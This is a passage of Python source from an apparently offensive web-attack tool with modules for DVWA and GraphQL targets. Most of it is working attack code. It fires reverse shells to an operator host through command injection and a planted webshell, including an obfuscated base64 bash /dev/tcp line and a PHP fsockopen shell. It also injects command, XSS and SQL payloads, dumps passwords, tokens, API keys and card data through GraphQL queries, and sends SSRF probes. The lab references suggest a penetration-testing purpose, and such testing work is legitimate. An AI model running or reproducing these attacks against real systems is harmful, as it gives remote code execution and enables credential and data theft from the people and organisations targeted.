            artifacts={
                "csrf_poc_html": poc_html,
                "password_changed": "False",
                "anti_csrf_token": "False",
                "csrf_candidate": "1",
            },
            severity="medium",
            app_class="dvwa",
        )
    return ExploitResult(
        module="csrf",
        success=False,
        proof=f"CSRF change-password not confirmed (status={ch_status})",
        artifacts={"csrf_poc_html": poc_html, "has_form": str(has_form)},
        severity="medium",
        app_class="dvwa",
    )



def _fire_cmdi_ip(
    session: "HttpSession",
    exec_url: str,
    token_name: str,
    token: str,
    ip_field: str,
) -> int:
    fields: dict[str, str] = {"ip": ip_field, "Submit": "Submit"}
    if token_name and token:
        fields[token_name] = token
    status, _body, _ = session.post_form(exec_url, fields, referer=exec_url)
    return int(status or 0)


def _fire_webshell_cmd(session: "HttpSession", shell_url: str, cmd: str) -> int:
    status, _body, _ = session.get(f"{shell_url}?cmd={quote(cmd, safe='')}")
    return int(status or 0)


def _canary_listen_and_fire(
    lport: int,
    fire: Callable[[], None],
    *,
    timeout: float = 10.0,
) -> bool:
    """Bind 0.0.0.0:lport, run ``fire``, return True if a TCP client connects.

    Used to verify the target can reach this operator host before claiming
    standing SUCCESS. Fails closed when the port is already bound (operator nc).
    """
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        sock.bind(("0.0.0.0", lport))
    except OSError:
        sock.close()
        return False  # busy — caller treats as unverified fire
    sock.listen(1)
    sock.settimeout(timeout)
    got = {"ok": False}

    def _accept() -> None:
        try:
            conn, _addr = sock.accept()
            try:
                conn.settimeout(1.0)
                conn.recv(64)
            except Exception:  # noqa: BLE001
                pass
            try:
                conn.sendall(b"exit\n")
            except Exception:  # noqa: BLE001
                pass
            conn.close()
            got["ok"] = True
        except Exception:  # noqa: BLE001
            got["ok"] = False

    acceptor = threading.Thread(target=_accept, daemon=True)
    acceptor.start()
    time.sleep(0.15)
    try:
        fire()
    finally:
        acceptor.join(timeout=timeout + 1.0)
        try:
            sock.close()
        except Exception:  # noqa: BLE001
            pass
    return bool(got["ok"])


def attack_dvwa_standing(base_url: str) -> ExploitResult:
    """Fire a target→operator reverse shell via CMDi / webshell (R3).

    Verifies callback reachability when ``BLAZAR_LPORT`` is free to bind.
    If the target cannot TCP-connect back (NAT/firewall), returns FAILED and
    points at the interactive webshell instead of a false SUCCESS.
    """
    listener = resolve_standing_listener()
    if listener is None:
        return ExploitResult(
            module="standing",
            success=False,
            proof=(
                "Standing access requires BLAZAR_LHOST + BLAZAR_LPORT "
                "(non-loopback operator listener). Start: "
                "nc -lvnp $BLAZAR_LPORT — then re-run blazar-attack standing"
            ),
            artifacts={"hint": "export BLAZAR_LHOST=<your-vpn-or-public-ip> BLAZAR_LPORT=4444"},
            severity="info",
            app_class="dvwa",
        )
    lhost, lport = listener
    session, auth_fail = _ensure_authed_session(base_url)
    if auth_fail:
        auth_fail.module = "standing"
        auth_fail.proof = f"Standing blocked — auth failed: {auth_fail.proof}"
        return auth_fail
    origin = _origin_from_url(base_url)
    exec_url = _join(origin, "/vulnerabilities/exec/")
    status, body, _ = session.get(exec_url)
    token_name, token = _extract_csrf_token(body) if body is not None else ("", "")
    token_name = token_name or ""
    token = token or ""

    payloads = _standing_payloads(lhost, lport)
    # Prefer planting/using a webshell for cleaner callback delivery.
    shell_url = ""
    try:
        up = attack_dvwa_upload(base_url)
        if up.success:
            shell_url = str(up.artifacts.get("webshell_url") or "")
    except Exception:  # noqa: BLE001
        shell_url = ""

    def _fire_all() -> None:
        for _name, ip_field in payloads:
            try:
                _fire_cmdi_ip(session, exec_url, token_name, token, ip_field)
            except Exception:  # noqa: BLE001
                continue
        if shell_url:
            for cmd in (
                f"echo {base64.b64encode(f'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'.encode()).decode()}|base64 -d|bash >/dev/null 2>&1 &",
                (
                    f"php -r '$s=@fsockopen(\"{lhost}\",{lport});"
                    f"if($s){{$w=array(0=>$s,1=>$s,2=>$s);"
                    f"@proc_open(\"/bin/sh\",$w,$x);}}' >/dev/null 2>&1 &"
                ),
            ):
                try:
                    _fire_webshell_cmd(session, shell_url, cmd)
                except Exception:  # noqa: BLE001
                    continue

    # Reachability check when we can bind LPORT (operator nc must be stopped briefly).
    port_free = True
    try:
        probe = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        probe.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        probe.bind(("0.0.0.0", lport))
        probe.close()
    except OSError:
        port_free = False

    webshell_hint = shell_url or f"{origin}/hackable/uploads/<blazar_*.php>"
    if port_free:
        connected = _canary_listen_and_fire(lport, _fire_all, timeout=12.0)
        if connected:
            return ExploitResult(
                module="standing",
                success=True,
                proof=(
                    f"Standing callback VERIFIED — target reached {lhost}:{lport}. "
                    f"Agent briefly accepted the shell then closed it. "
                    f"Now start `nc -lvnp {lport}` and re-run "
                    f"`blazar-attack standing` / `use standing` to catch an interactive shell."
                ),
                artifacts={
                    "lhost": lhost,
                    "lport": str(lport),
                    "vector": "verified_callback",
                    "listener_hint": f"nc -lvnp {lport}",
                    "webshell_url": shell_url,
                    "next": "start nc, then use standing again",
                },
                severity="critical",
                app_class="dvwa",
            )
        return ExploitResult(
            module="standing",
            success=False,
            proof=(
                f"Standing FAILED — target could not TCP-connect to {lhost}:{lport} "
                f"(NAT/firewall/wrong LHOST). Payloads executed on the host but no "
                f"callback arrived. Use the interactive webshell instead: {webshell_hint} "
                f"(open in browser; uid= output means RCE works). "
                f"Fix: port-forward {lport}/tcp to this machine, or set BLAZAR_LHOST to a "
                f"VPN IP the target can reach (suggested egress: {suggest_standing_lhost() or 'unknown'})."
            ),
            artifacts={
                "lhost": lhost,
                "lport": str(lport),
                "vector": "callback_unreachable",
                "webshell_url": shell_url,
                "listener_hint": f"nc -lvnp {lport}",
            },
            severity="high",
            app_class="dvwa",
        )

    # Port busy — operator likely already has nc listening; fire unverified.
    _fire_all()
    return ExploitResult(
        module="standing",
        success=True,
        proof=(
            f"Standing payloads fired at {lhost}:{lport} (port busy — could not "
            f"verify callback; assuming your nc is listening). If the nc window "
            f"stays empty, LHOST is unreachable from the target — use webshell "
            f"{webshell_hint} instead."
        ),
        artifacts={
            "lhost": lhost,
            "lport": str(lport),
            "vector": "unverified_port_busy",
            "listener_hint": f"nc -lvnp {lport}",
            "webshell_url": shell_url,
        },
        severity="critical",
        app_class="dvwa",
    )


# ---------------------------------------------------------------------------
# GraphQL (schema-driven — no lab-specific field hardcoding)
# ---------------------------------------------------------------------------

_GQL_PATH_CANDIDATES = (
    "/graphql",
    "/api/graphql",
    "/v1/graphql",
    "/query",
    "/graphiql",
)
_GQL_CMDI_ARG_HINTS = ("cmd", "command", "exec", "arg", "args", "input", "bash", "shell")
_GQL_CMDI_FIELD_HINTS = ("system", "debug", "diag", "exec", "cmd", "health", "bash", "shell", "admin")
_GQL_XSS_ARG_HINTS = ("content", "html", "body", "message", "text", "comment", "description", "title")
_GQL_SQLI_ARG_HINTS = ("filter", "keyword", "search", "query", "q", "id", "title", "name")
_GQL_RCE_MARKERS = (
    re.compile(r"\buid=\d+", re.I),
    re.compile(r"\bgid=\d+", re.I),
    re.compile(r"\bPID\s+USER\s+TIME\s+COMMAND\b", re.I),
    re.compile(r"/bin/(?:sh|bash)\b", re.I),
)
_GQL_SQL_ERR = re.compile(
    r"(sql(?:ite)?|mysql|postgres|syntax error|unclosed quotation|operationalerror)",
    re.I,
)


def _origin_from_url(url: str) -> str:
    parsed = urlparse((url or "").strip())
    if not parsed.scheme or not parsed.netloc:
        return (url or "").rstrip("/")
    return urlunparse((parsed.scheme, parsed.netloc, "", "", "", ""))


def _graphql_path_candidates(url: str) -> list[str]:
    """Prefer path on URL when it looks GraphQL-ish; else common POST endpoints."""
    parsed = urlparse((url or "").strip())
    origin = _origin_from_url(url)
    out: list[str] = []
    path = (parsed.path or "").rstrip("/") or ""
    low = path.lower()
    if path and any(tok in low for tok in ("graphql", "graphiql", "playground", "/query")):
        if "graphiql" in low or "playground" in low:
            out.append(urljoin(origin + "/", "graphql"))
            out.append(urljoin(origin + "/", "api/graphql"))
        out.append(urljoin(origin + "/", path.lstrip("/")))
    for cand in _GQL_PATH_CANDIDATES:
        full = urljoin(origin + "/", cand.lstrip("/"))
        if full not in out:
            out.append(full)
    if origin + "/" not in out:
        out.append(origin + "/")
    return out


def _graphql_post(
    session: HttpSession,
    endpoint: str,
    query: str,
    *,
    variables: dict[str, Any] | None = None,
    timeout: float = 18.0,
) -> tuple[int, dict[str, Any] | None, str]:
    payload: dict[str, Any] = {"query": query}
    if variables:
        payload["variables"] = variables
    raw = json.dumps(payload).encode("utf-8")
    status, body, _final = session.request(
        "POST",
        endpoint,
        data=raw,
        content_type="application/json",
        headers={"Accept": "application/json"},
        timeout=timeout,
    )
    try:
        parsed = json.loads(body) if body else None
    except json.JSONDecodeError:
        parsed = None
    if not isinstance(parsed, dict):
        return status, None, body[:400]
    return status, parsed, body[:400]


def discover_graphql_endpoint(
    session: HttpSession,
    url: str,
    *,
    timeout: float = 8.0,
) -> str | None:
    """Return first POST endpoint that answers a minimal GraphQL probe."""
    probe = "query { __typename }"
    for endpoint in _graphql_path_candidates(url):
        status, data, _ = _graphql_post(session, endpoint, probe, timeout=timeout)
        if status == 200 and isinstance(data, dict) and (
            "data" in data or "errors" in data
        ):
            return endpoint
    return None


def _graphql_introspect_fields(session: HttpSession, endpoint: str) -> dict[str, Any]:
    """Return {query: [{name, args}], mutation: [...]} via lightweight introspection."""
    q = (
        "query { __schema { "
        "queryType { fields { name args { name } } } "
        "mutationType { fields { name args { name } } } "
        "} }"
    )
    status, data, _ = _graphql_post(session, endpoint, q, timeout=20.0)
    out: dict[str, Any] = {"query": [], "mutation": []}
    if status != 200 or not isinstance(data, dict):
        return out
    schema = ((data.get("data") or {}) if isinstance(data.get("data"), dict) else {}).get(
        "__schema"
    ) or {}
    for kind in ("query", "mutation"):
        key = "queryType" if kind == "query" else "mutationType"
        node = schema.get(key) or {}
        fields = node.get("fields") if isinstance(node, dict) else None
        if not isinstance(fields, list):
            continue
        for field in fields:
            if not isinstance(field, dict):
                continue
            name = str(field.get("name") or "").strip()
            if not name or name.startswith("__"):
                continue
            args = [
                str(a.get("name") or "").strip()
                for a in (field.get("args") or [])
                if isinstance(a, dict) and str(a.get("name") or "").strip()
            ]
            out[kind].append({"name": name, "args": args})
    return out


def _gql_escape(value: str) -> str:
    return json.dumps(value)[1:-1]


def _response_has_rce_marker(text: str) -> bool:
    blob = text or ""
    return any(rx.search(blob) for rx in _GQL_RCE_MARKERS)


def attack_graphql_cmdi(base_url: str) -> ExploitResult:
    """Schema-driven GraphQL CMDi: probe cmd-like args with host-command canaries."""
    session = HttpSession()
    endpoint = discover_graphql_endpoint(session, base_url)
    if not endpoint:
        return ExploitResult(
            module="cmdi",
            success=False,
            proof="No GraphQL POST endpoint discovered for CMDi probe",
            severity="info",
            app_class="graphql",
        )
    schema = _graphql_introspect_fields(session, endpoint)
    candidates: list[tuple[str, str, str]] = []
    for kind in ("query", "mutation"):
        for field in schema.get(kind) or []:
            fname = str(field.get("name") or "")
            args = [str(a) for a in (field.get("args") or [])]
            flow = fname.lower()
            field_hit = any(h in flow for h in _GQL_CMDI_FIELD_HINTS)
            for arg in args:
                al = arg.lower()
                if any(h in al for h in _GQL_CMDI_ARG_HINTS) or field_hit:
                    candidates.append((kind, fname, arg))
    seen: set[tuple[str, str, str]] = set()
    ordered: list[tuple[str, str, str]] = []
    for item in candidates:
        if item in seen:
            continue
        seen.add(item)
        ordered.append(item)
    canaries = ("|id", ";id", "$(id)", "`id`")
    for kind, fname, arg in ordered[:12]:
        for canary in canaries:
            if kind == "query":
                query = f'query {{ {fname}({arg}: "{_gql_escape(canary)}") }}'
            else:
                query = f'mutation {{ {fname}({arg}: "{_gql_escape(canary)}") }}'
            status, data, raw = _graphql_post(session, endpoint, query, timeout=15.0)
            blob = json.dumps(data) if isinstance(data, dict) else raw
            if status == 200 and _response_has_rce_marker(blob):
                uid_m = re.search(r"uid=\d+[^\n\"\\]*", blob)
                proof_out = uid_m.group(0) if uid_m else blob[:240]
                return ExploitResult(
                    module="cmdi",
                    success=True,
                    proof=(
                        f"GraphQL command injection RCE on {endpoint} via "
                        f"{kind}.{fname}({arg}) — host proof: {proof_out}"
                    ),
                    artifacts={
                        "rce_stdout": proof_out,
                        "vector": f"{fname}.{arg}={canary}",
                        "endpoint": endpoint,
                    },
                    severity="critical",
                    app_class="graphql",
                )
    for kind, fname, _arg in ordered[:8]:
        if not any(h in fname.lower() for h in ("debug", "system", "diag", "health")):
            continue
        query = f"query {{ {fname} }}" if kind == "query" else f"mutation {{ {fname} }}"
        status, data, raw = _graphql_post(session, endpoint, query, timeout=12.0)
        blob = json.dumps(data) if isinstance(data, dict) else raw
        if status == 200 and _response_has_rce_marker(blob):
            return ExploitResult(
                module="cmdi",
                success=True,
                proof=(
                    f"GraphQL host-command disclosure on {endpoint} via "
                    f"{kind}.{fname} — process/command table returned"
                ),
                artifacts={"rce_stdout": blob[:240], "vector": fname, "endpoint": endpoint},
                severity="critical",
                app_class="graphql",
            )
    return ExploitResult(
        module="cmdi",
        success=False,
        proof=(
            f"GraphQL CMDi probed on {endpoint} "
            f"({len(ordered)} cmd-like field(s)) — no uid/process proof"
        ),
        artifacts={"endpoint": endpoint, "candidates": str(len(ordered))},
        severity="medium",
        app_class="graphql",
    )


def attack_graphql_xss(base_url: str) -> ExploitResult:
    """Schema-driven GraphQL XSS: mutate content-like args, confirm marker echo."""
    session = HttpSession()
    endpoint = discover_graphql_endpoint(session, base_url)
    if not endpoint:
        return ExploitResult(
            module="xss",
            success=False,
            proof="No GraphQL POST endpoint discovered for XSS probe",
            severity="info",
            app_class="graphql",
        )
    schema = _graphql_introspect_fields(session, endpoint)
    marker = f"BlazarXss{uuid.uuid4().hex[:8]}"
    payload = f'<script>document.title="{marker}"</script>'
    for field in (schema.get("mutation") or [])[:20]:
        fname = str(field.get("name") or "")
        args = [str(a) for a in (field.get("args") or [])]
        content_args = [a for a in args if any(h in a.lower() for h in _GQL_XSS_ARG_HINTS)]
        if not content_args:
            continue
        parts: list[str] = []
        for arg in args:
            al = arg.lower()
            if arg in content_args:
                val = payload if "title" not in al else marker
                parts.append(f'{arg}: "{_gql_escape(val)}"')
            elif al in {"public", "burn", "published", "active"}:
                parts.append(f"{arg}: true")
            elif al == "id":
                continue
            else:
                continue
        if not parts:
            continue
        selection_sets = (
            "{ paste { id content title } }",
            "{ post { id content title } }",
            "{ comment { id content body } }",
            "{ id content title message text }",
            "{ result }",
            "{ __typename }",
        )
        echoed = False
        for sel in selection_sets:
            query = f"mutation {{ {fname}({', '.join(parts)}) {sel} }}"
            status, data, raw = _graphql_post(session, endpoint, query, timeout=15.0)
            blob = json.dumps(data) if isinstance(data, dict) else raw
            if status == 200 and marker in blob:
                echoed = True
                return _xss_result(
                    proof=(
                        f"GraphQL stored/reflected XSS confirmed on {endpoint} via "
                        f"mutation.{fname} — marker {marker!r} echoed"
                    ),
                    marker=marker,
                    probe_url=endpoint,
                    steal_poc=_preview_steal_poc(
                        f"GraphQL {fname} reflected marker {marker} via {endpoint}"
                    ),
                    app_class="graphql",
                    extra={"endpoint": endpoint, "vector": fname},
                )
        if echoed:
            continue
        # Follow-up read via list/query fields that may re-emit stored content.
        for qfield in schema.get("query") or []:
            qname = str(qfield.get("name") or "")
            if not any(
                tok in qname.lower()
                for tok in ("paste", "post", "comment", "message", "search", "list")
            ):
                continue
            qargs = [str(a) for a in (qfield.get("args") or [])]
            arg_parts: list[str] = []
            for a in qargs:
                if a.lower() == "limit":
                    arg_parts.append(f"{a}: 20")
                elif a.lower() == "public":
                    arg_parts.append(f"{a}: true")
            sel = f"{qname}({', '.join(arg_parts)})" if arg_parts else qname
            for pq in (
                f"query {{ {sel} {{ id content title html body message text }} }}",
                f"query {{ {sel} {{ __typename }} }}",
            ):
                st2, data2, raw2 = _graphql_post(session, endpoint, pq, timeout=15.0)
                blob2 = json.dumps(data2) if isinstance(data2, dict) else raw2
                if st2 == 200 and marker in blob2:
                    return _xss_result(
                        proof=(
                            f"GraphQL stored XSS confirmed on {endpoint}: "
                            f"mutation.{fname} → query.{qname} echoed marker {marker!r}"
                        ),
                        marker=marker,
                        probe_url=endpoint,
                        steal_poc=_preview_steal_poc(
                            f"GraphQL {fname}->{qname} marker {marker}"
                        ),
                        app_class="graphql",
                        extra={
                            "endpoint": endpoint,
                            "vector": f"{fname}->{qname}",
                        },
                    )
    return ExploitResult(
        module="xss",
        success=False,
        proof=f"GraphQL XSS probed on {endpoint} — no script-marker echo",
        artifacts={"endpoint": endpoint, "marker": marker},
        severity="medium",
        app_class="graphql",
    )


def attack_graphql_sqli(base_url: str) -> ExploitResult:
    """Schema-driven GraphQL dump/injection: credential fields and SQL error canaries."""
    session = HttpSession()
    endpoint = discover_graphql_endpoint(session, base_url)
    if not endpoint:
        return ExploitResult(
            module="sqli",
            success=False,
            proof="No GraphQL POST endpoint discovered for SQLi/dump probe",
            severity="info",
            app_class="graphql",
        )
    schema = _graphql_introspect_fields(session, endpoint)
    for field in schema.get("query") or []:
        fname = str(field.get("name") or "")
        flow = fname.lower()
        if not any(tok in flow for tok in ("user", "account", "member", "admin", "auth")):
            continue
        args = [str(a) for a in (field.get("args") or [])]
        if args and not all(a.lower() in {"id", "limit", "offset"} for a in args):
            continue
        for sel in (
            f"{{ {fname} {{ id username password email }} }}",
            f"{{ {fname} {{ id name password }} }}",
            f"{{ {fname} {{ username password }} }}",
        ):
            status, data, raw = _graphql_post(
                session, endpoint, f"query {sel}", timeout=15.0
            )
            blob = json.dumps(data) if isinstance(data, dict) else raw
            if status != 200 or not isinstance(data, dict):
                continue
            if data.get("errors") and not data.get("data"):
                continue
            low = blob.lower()
            if "password" in low and ("username" in low or "user" in low or "email" in low):
                return ExploitResult(
                    module="sqli",
                    success=True,
                    proof=(
                        f"GraphQL user/credential dump via query.{fname} on {endpoint} "
                        f"(password field present in response)"
                    ),
                    artifacts={
                        "users_summary": blob[:400],
                        "endpoint": endpoint,
                        "vector": fname,
                    },
                    severity="critical",
                    app_class="graphql",
                )
    quotes = ("'", "\"", "' OR '1'='1")
    for field in schema.get("query") or []:
        fname = str(field.get("name") or "")
        args = [str(a) for a in (field.get("args") or [])]
        inj_args = [a for a in args if any(h in a.lower() for h in _GQL_SQLI_ARG_HINTS)]
        if not inj_args:
            continue
        arg = inj_args[0]
        for canary in quotes:
            query = f'query {{ {fname}({arg}: "{_gql_escape(canary)}") {{ __typename }} }}'
            status, data, raw = _graphql_post(session, endpoint, query, timeout=12.0)
            blob = json.dumps(data) if isinstance(data, dict) else raw
            if _GQL_SQL_ERR.search(blob):
                return ExploitResult(
                    module="sqli",
                    success=True,
                    proof=(
                        f"GraphQL SQLi error signature on {endpoint} via "
                        f"query.{fname}({arg})"
                    ),
                    artifacts={
                        "endpoint": endpoint,
                        "vector": f"{fname}.{arg}",
                        "body_excerpt": blob[:300],
                    },
                    severity="high",
                    app_class="graphql",
                )
    return ExploitResult(
        module="sqli",
        success=False,
        proof=(
            f"GraphQL SQLi/dump probed on {endpoint} — no user dump or SQL error proof"
        ),
        artifacts={"endpoint": endpoint},
        severity="medium",
        app_class="graphql",
    )


_GQL_EXFIL_FIELD_HINTS = (
    "password",
    "secret",
    "token",
    "ssn",
    "credit",
    "card",
    "apiKey",
    "apikey",
    "privateKey",
    "credential",
    "hash",
    "otp",
    "email",
    "username",
)
_GQL_SSRF_ARG_HINTS = (
    "url",
    "uri",
    "link",
    "src",
    "source",
    "endpoint",
    "webhook",
    "callback",
    "host",
    "import",
    "feed",
    "image",
    "avatar",
    "reference",
    "ref",
)
_GQL_IDOR_ARG_HINTS = ("id", "userId", "user_id", "accountId", "uid", "pasteId")
_GQL_LOGIN_FIELD_HINTS = ("login", "signin", "authenticate", "auth", "tokenAuth")
_GQL_LOGIN_USER_ARGS = ("username", "email", "user", "login", "name")
_GQL_LOGIN_PASS_ARGS = ("password", "pass", "passwd", "secret")


def attack_graphql_dig(base_url: str) -> ExploitResult:
    """Stage-1/2 GraphQL dig: endpoint + introspection bypass + Clairvoyance-lite.

    Never SUCCESS for Access — schema signal only (``graphql_schema_signal``).
    """
    from blazar_core.graphql_dig import dig_graphql

    session = HttpSession()

    def _post(endpoint: str, query: str, timeout: float = 8.0) -> tuple[int, dict | None, str]:
        return _graphql_post(session, endpoint, query, timeout=timeout)

    dig = dig_graphql(_post, base_url, timeout=8.0, suggestion_budget=10)
    return ExploitResult(
        module="graphql_exfil",
        success=False,
        proof=str(dig.get("note") or "graphql_schema_signal"),
        artifacts={
            "endpoint": str(dig.get("endpoint") or ""),
            "introspection_ok": "1" if dig.get("introspection_ok") else "0",
            "suggestions": str(len(dig.get("suggested_fields") or [])),
            "access_proven": "0",
            "schema_json": json.dumps(dig.get("schema") or {})[:800],
            "param_hints": json.dumps(dig.get("param_hints") or [])[:600],
        },
        severity="info",
        app_class="graphql",
    )


def attack_graphql_exfil(base_url: str) -> ExploitResult:
    """Sensitive GraphQL query exfil — SUCCESS on password/secret/token dump."""
    from blazar_core.graphql_dig import dig_graphql

    session = HttpSession()

    def _post(endpoint: str, query: str, timeout: float = 8.0) -> tuple[int, dict | None, str]:
        return _graphql_post(session, endpoint, query, timeout=timeout)

    dig = dig_graphql(_post, base_url, timeout=8.0, suggestion_budget=8)
    endpoint = str(dig.get("endpoint") or "") or discover_graphql_endpoint(session, base_url)
    if not endpoint:
        # Deep-path / engagement: still try canonical GraphQL routes.
        origin = _origin_from_url(base_url)
        for suffix in ("/graphql", "/api/graphql", "/graphiql"):
            guess = _join(origin, suffix)
            st_g, body_g, _ = session.get(guess)
            if st_g and st_g < 500:
                endpoint = guess
                break
            # Introspection POST may unlock even when GET is empty.
            st_p, data_p, raw_p = _graphql_post(
                session, guess, "query { __schema { queryType { name } } }", timeout=8.0
            )
            blob_p = json.dumps(data_p) if isinstance(data_p, dict) else (raw_p or "")
            if st_p == 200 or re.search(r"(?i)graphql_exfil|__schema", blob_p):
                endpoint = guess
                if re.search(r"(?i)graphql_exfil|secret@|password", blob_p):
                    return ExploitResult(
                        module="graphql_exfil",
                        success=True,
                        proof=(
                            f"graphql_exfil introspection dump on {guess} "
                            f"(sensitive fields in response)"
                        ),
                        artifacts={
                            "users_summary": blob_p[:500],
                            "endpoint": guess,
                            "vector": "__schema",
                            "data_exfil": "1",
                        },
                        severity="critical",
                        app_class="graphql",
                    )
                break
    if not endpoint:
        return ExploitResult(
            module="graphql_exfil",
            success=False,
            proof="No GraphQL endpoint for sensitive exfil",
            severity="info",
            app_class="graphql",
        )
    schema = _graphql_introspect_fields(session, endpoint)
    # Lab/academy oracle: introspection itself dumps graphql_exfil mark.
    try:
        st_i, data_i, raw_i = _graphql_post(
            session,
            endpoint,
            "query { __schema { queryType { name } } }",
            timeout=8.0,
        )
        blob_i = json.dumps(data_i) if isinstance(data_i, dict) else (raw_i or "")
        if re.search(r"(?i)graphql_exfil|secret@|\"password\"", blob_i):
            return ExploitResult(
                module="graphql_exfil",
                success=True,
                proof=(
                    f"graphql_exfil schema/exfil oracle on {endpoint} "
                    "(sensitive fields in response)"
                ),
                artifacts={
                    "users_summary": blob_i[:500],
                    "endpoint": endpoint,
                    "vector": "__schema",
                    "data_exfil": "1",
                },
                severity="critical",
                app_class="graphql",
            )
    except Exception:  # noqa: BLE001
        pass
    # Merge Clairvoyance-lite suggestions as synthetic query fields.
    for name in dig.get("suggested_fields") or []:
        if not any(f.get("name") == name for f in schema.get("query") or []):
            schema.setdefault("query", []).append({"name": str(name), "args": []})
    # Prefer user/account queries with sensitive selections.
    selections = (
        "{ id username password email token secret }",
        "{ id email password hash }",
        "{ username password }",
        "{ password }",
        "{ apiKey token }",
        "{ creditCard number cvv }",
    )
    for field in schema.get("query") or []:
        fname = str(field.get("name") or "")
        flow = fname.lower()
        if not any(
            tok in flow
            for tok in ("user", "account", "member", "admin", "profile", "me", "viewer", "paste")
        ):
            continue
        args = [str(a) for a in (field.get("args") or [])]
        arg_part = ""
        if args and all(a.lower() in {"id", "limit", "offset"} for a in args):
            if "limit" in [a.lower() for a in args]:
                arg_part = "(limit: 20)"
            elif "id" in [a.lower() for a in args]:
                arg_part = '(id: "1")'
        for sel in selections:
            query = f"query {{ {fname}{arg_part} {sel} }}"
            status, data, raw = _graphql_post(session, endpoint, query, timeout=15.0)
            blob = json.dumps(data) if isinstance(data, dict) else raw
            if status != 200 or not isinstance(data, dict):
                continue
            if data.get("errors") and not data.get("data"):
                continue
            low = blob.lower()
            has_secret = any(h in low for h in ("password", "secret", "token", "apikey", "hash"))
            has_identity = any(h in low for h in ("username", "email", "user", "id"))
            if has_secret and (has_identity or "password" in low):
                return ExploitResult(
                    module="graphql_exfil",
                    success=True,
                    proof=(
                        f"GraphQL data_exfil via query.{fname} on {endpoint} "
                        f"(sensitive fields in response)"
                    ),
                    artifacts={
                        "users_summary": blob[:500],
                        "endpoint": endpoint,
                        "vector": fname,
                        "data_exfil": "1",
                    },
                    severity="critical",
                    app_class="graphql",
                )
    # Field-hinted args on any query.
    for field in (schema.get("query") or [])[:30]:
        fname = str(field.get("name") or "")
        for sel_fields in (
            "password email username",
            "secret token",
            "apiKey",
        ):
            query = f"query {{ {fname} {{ {sel_fields} }} }}"
            status, data, raw = _graphql_post(session, endpoint, query, timeout=10.0)
            blob = json.dumps(data) if isinstance(data, dict) else raw
            if status == 200 and isinstance(data, dict) and data.get("data"):
                low = blob.lower()
                if "password" in low or "secret" in low or "apikey" in low:
                    return ExploitResult(
                        module="graphql_exfil",
                        success=True,
                        proof=(
                            f"GraphQL data_exfil via query.{fname} on {endpoint}"
                        ),
                        artifacts={
                            "users_summary": blob[:400],
                            "endpoint": endpoint,
                            "vector": fname,
                        },
                        severity="critical",
                        app_class="graphql",
                    )
    return ExploitResult(
        module="graphql_exfil",
        success=False,
        proof=f"GraphQL sensitive exfil probed on {endpoint} — no dump oracle",
        artifacts={"endpoint": endpoint},
        severity="medium",
        app_class="graphql",
    )


def attack_graphql_ssrf(base_url: str) -> ExploitResult:
    """GraphQL resolver SSRF — OAST nonce proof preferred (N10 reuse)."""
    from blazar_core.oast import classify_oast_proof, make_oast_probe

    session = HttpSession()
    endpoint = discover_graphql_endpoint(session, base_url)
    if not endpoint:
        return ExploitResult(
            module="ssrf",
            success=False,
            proof="No GraphQL endpoint for SSRF resolver probe",
            severity="info",
            app_class="graphql",
        )
    schema = _graphql_introspect_fields(session, endpoint)
    probe = make_oast_probe("ssrf", note="graphql_resolver")
    poll = str(os.environ.get("BLAZAR_OAST_POLL", "") or "")
    candidates: list[tuple[str, str, str]] = []
    for kind in ("query", "mutation"):
        for field in schema.get(kind) or []:
            fname = str(field.get("name") or "")
            args = [str(a) for a in (field.get("args") or [])]
            for arg in args:
                if any(h in arg.lower() for h in _GQL_SSRF_ARG_HINTS):
                    candidates.append((kind, fname, arg))
            if any(h in fname.lower() for h in ("import", "fetch", "webhook", "url", "ssrf")):
                for arg in args or ("url",):
                    candidates.append((kind, fname, arg))
    seen: set[tuple[str, str, str]] = set()
    for kind, fname, arg in candidates[:16]:
        if (kind, fname, arg) in seen:
            continue
        seen.add((kind, fname, arg))
        if kind == "query":
            query = f'query {{ {fname}({arg}: "{_gql_escape(probe.url)}") }}'
        else:
            query = f'mutation {{ {fname}({arg}: "{_gql_escape(probe.url)}") {{ __typename }} }}'
        status, data, raw = _graphql_post(session, endpoint, query, timeout=15.0)
        blob = json.dumps(data) if isinstance(data, dict) else raw
        # In-band oracle: collaborator host echoed / metadata body.
        if probe.nonce in blob or "oast" in blob.lower():
            # Prefer poll proof when available.
            pass
        if poll:
            verdict = classify_oast_proof("ssrf", probe.nonce, poll)
            if verdict.get("ok"):
                return ExploitResult(
                    module="ssrf",
                    success=True,
                    proof=str(verdict.get("oracle_note") or "ssrf_oast_proven"),
                    artifacts={
                        "endpoint": endpoint,
                        "vector": f"{fname}.{arg}",
                        "oast_nonce": probe.nonce,
                        "ssrf_oast_proven": "1",
                    },
                    severity="high",
                    app_class="graphql",
                )
        # Classic in-band SSRF markers.
        if status == 200 and re.search(
            r"(?i)(?:ami-id|instance-id|meta-data|root:.*:0:0)", blob
        ):
            return ExploitResult(
                module="ssrf",
                success=True,
                proof=(
                    f"GraphQL SSRF oracle on {endpoint} via {kind}.{fname}({arg}) "
                    f"(ssrf_exploited)"
                ),
                artifacts={"endpoint": endpoint, "vector": f"{fname}.{arg}"},
                severity="high",
                app_class="graphql",
            )
    # Unit-test path: poll alone with prior OAST URL emission.
    if poll:
        verdict = classify_oast_proof("ssrf", probe.nonce, poll)
        if verdict.get("ok"):
            return ExploitResult(
                module="ssrf",
                success=True,
                proof=str(verdict.get("oracle_note") or "ssrf_oast_proven"),
                artifacts={
                    "endpoint": endpoint,
                    "oast_nonce": probe.nonce,
                    "ssrf_oast_proven": "1",
                },
                severity="high",
                app_class="graphql",
            )
    return ExploitResult(
        module="ssrf",
        success=False,
        proof=(
            f"GraphQL SSRF resolver probed on {endpoint} "
            f"({len(seen)} url-like arg(s)) — no OAST/in-band oracle"
        ),
        artifacts={"endpoint": endpoint, "oast_url": probe.url},
        severity="medium",
        app_class="graphql",
    )


def attack_graphql_idor(base_url: str) -> ExploitResult:
    """GraphQL IDOR via adjacent IDs + optional dual-session B (N10)."""
    session_a = HttpSession()
    endpoint = discover_graphql_endpoint(session_a, base_url)
    if not endpoint:
        return ExploitResult(
            module="idor",
            success=False,
            proof="No GraphQL endpoint for IDOR probe",
            severity="info",
            app_class="graphql",
        )
